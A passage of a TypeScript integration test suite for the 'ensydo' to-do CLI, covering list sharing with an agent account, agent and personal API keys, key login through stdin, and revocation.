    expect((await carol.ensydo('unshare', 'Agents', ann.email)).err).toMatch(
      /Only the owner can remove people/,
    );
    // He takes his agent out again (from the area's lists too).
    expect((await carol.ensydo('unshare', 'Team', 'claude')).out).toBe(
      'Removed claude from "Team".',
    );
    expect(await box.json<{ name: string }[]>('lists')).toEqual([]);
  });

  it('logs each machine in with an agent key of its own; revoking signs them all out (oWEeDNxJ)', async () => {
    const carol = cli(`carol-${randomUUID()}@example.com`);
    expect((await carol.ensydo('signup', app.url, carol.email)).code).toBe(0);
    await carol.json('agent', 'add', 'Claude');
    expect((await carol.ensydo('list', 'add', 'Work')).code).toBe(0);
    expect((await carol.ensydo('share', 'work', 'claude')).code).toBe(0);
    const made = await carol.ensydo('agent', 'key', 'claude', 'cloud');
    expect(made.code).toBe(0);
    const key = made.out.match(/^ {2}(ensydo_agent_\S+)$/m)?.[1];
    expect(key).toBeTruthy();
    // The key isn't in the login command (it'd be in ps and the shell's history).
    expect(made.out).toContain(`ensydo login ${app.url} --key -`);
    expect((await carol.ensydo('agent', 'key', 'nobody')).err).toMatch(/No agent "nobody"/);

    const machines = [cli('unused'), cli('unused')];
    for (const box of machines) {
      box.given.apiKey = key! + '\n';
      const res = await box.ensydo('login', app.url, '--key', '-');
      expect(res.err).toBe('');
      expect(res.out).toMatch(new RegExp(`Logged in as Claude, an agent of ${carol.email}`));
      expect((await box.json<{ name: string }[]>('lists')).map((l) => l.name)).toEqual(['Work']);
      expect((await box.ensydo('whoami')).out).toMatch(/^Claude \(an agent of /);
    }
    // Both stay signed in: each has a session of its own.
    for (const box of machines) expect((await box.ensydo('sync')).code).toBe(0);

    await sql`delete from api_keys where user_id = (
      select id from users where owner_id = (
        select id from users where email_hmac = ${emailLookup(carol.email)}))`;
    for (const box of machines) expect((await box.ensydo('sync')).code).not.toBe(0);
    const late = cli('unused');
    late.given.apiKey = key!;
    expect((await late.ensydo('login', app.url, '--key', '-')).err).toMatch(/revoked\?/);
  });
});

describe('cli API keys', () => {
  it('logs in as the person with a key, sees all their lists, and stops working once revoked', async () => {
    const carol = cli(`carol-${randomUUID()}@example.com`);
    expect((await carol.ensydo('signup', app.url, carol.email)).code).toBe(0);
    expect((await carol.ensydo('list', 'add', 'Private')).code).toBe(0);
    expect((await carol.ensydo('add', 'Secret plan', '--list', 'Private')).code).toBe(0);
    expect((await carol.ensydo('keys')).out).toBe('No API keys yet: ensydo key add <name>');
    const made = await carol.ensydo('key', 'add', 'Backup', 'script');
    expect(made.out).toMatch(/shown only now/);
    // The key on its own line, the command with `--key -`: pasted, it stays out of ps and history.
    const key = made.out.match(/^ {2}(ensydo_key_[\w-]{43})$/m)![1]!;
    expect(made.out.split('\n')).toContain(`  ensydo login ${app.url} --key -`);
    expect(made.out).not.toMatch(/--key ensydo_key_/);

    const box = cli('unused');
    expect((await box.ensydo('login', app.url, '--key', 'not a key')).err).toMatch(
      /isn't an API key/,
    );
    const login = await box.ensydo('login', app.url, '--key', key);
    expect(login.err).toBe('');
    expect(login.out).toMatch(`Logged in as ${carol.email} with an API key`);
    expect((await box.ensydo('whoami')).out).toMatch(`${carol.email} on ${app.url} (API key)`);
    // Everything of the person's, and it writes as them.
    expect((await box.json<{ name: string }[]>('lists')).map((l) => l.name).sort()).toEqual([
      'Inbox',
      'Private',
    ]);
    expect((await box.json<Task[]>('ls', 'Private')).map((t) => t.title)).toEqual(['Secret plan']);
    expect((await box.ensydo('add', 'From the script', '--list', 'Private')).code).toBe(0);
    expect((await carol.json<Task[]>('ls', 'Private')).map((t) => t.title).sort()).toEqual([
      'From the script',
      'Secret plan',
    ]);
    // A key's session can't make keys.
    expect((await box.ensydo('key', 'add', 'More')).code).toBe(1);

    // `--key -` takes it from ENSYDO_API_KEY or stdin, so it stays off the command line.
    const piped = cli('unused');
    expect((await piped.ensydo('login', app.url, '--key', '-')).err).toBe(
      'ensydo: No API key: set ENSYDO_API_KEY or pipe it to stdin',
    );
    piped.given.apiKey = key + '\n';
    const fromStdin = await piped.ensydo('login', app.url, '--key', '-');
    expect(fromStdin.err).toBe('');
    expect(fromStdin.out).toMatch(`Logged in as ${carol.email} with an API key`);

    const listed = (await carol.ensydo('keys')).out;
    expect(listed).toMatch(/Backup script {2}last used \d{4}-\d\d-\d\d \d\d:\d\d/);
    expect((await carol.ensydo('key', 'revoke', 'nope')).err).toBe('ensydo: No API key "nope"');
    expect((await carol.ensydo('key', 'revoke', 'backup script')).out).toBe(
      'Revoked Backup script.',
    );
    expect((await box.ensydo('sync')).err).toMatch(/Logged out/);
    expect((await cli('unused').ensydo('login', app.url, '--key', key)).err).toMatch(
      /doesn't know this key/,
    );
  });
});
